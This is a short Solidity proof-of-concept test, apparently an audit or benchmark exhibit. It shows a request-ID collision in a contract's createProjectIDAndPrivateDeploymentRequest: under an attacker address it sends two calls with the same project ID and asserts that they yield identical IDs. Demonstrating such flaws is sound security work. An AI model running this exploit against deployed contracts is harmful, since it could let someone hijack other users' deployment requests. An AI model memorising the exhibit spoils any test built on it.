// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        bytes32 pid = keccak256("collision-project");
        string memory proposal = "base64-proposal";
        address worker1 = address(0x1111);
        address worker2 = address(0x2222);

        vm.startPrank(attacker);

        bytes32 requestID1 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, worker1, "https://worker1.example"
        );

        bool secondSucceeded;
        bytes32 requestID2;

        try blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, worker2, "https://worker2.example"
        ) returns (bytes32 id) {
            requestID2 = id;
            secondSucceeded = true;
        } catch {
            secondSucceeded = false;
        }

        vm.stopPrank();

        assertTrue(secondSucceeded, "second private deployment request reverted");
        assertEq(requestID1, requestID2, "private deployment request IDs did not collide");
    }
}
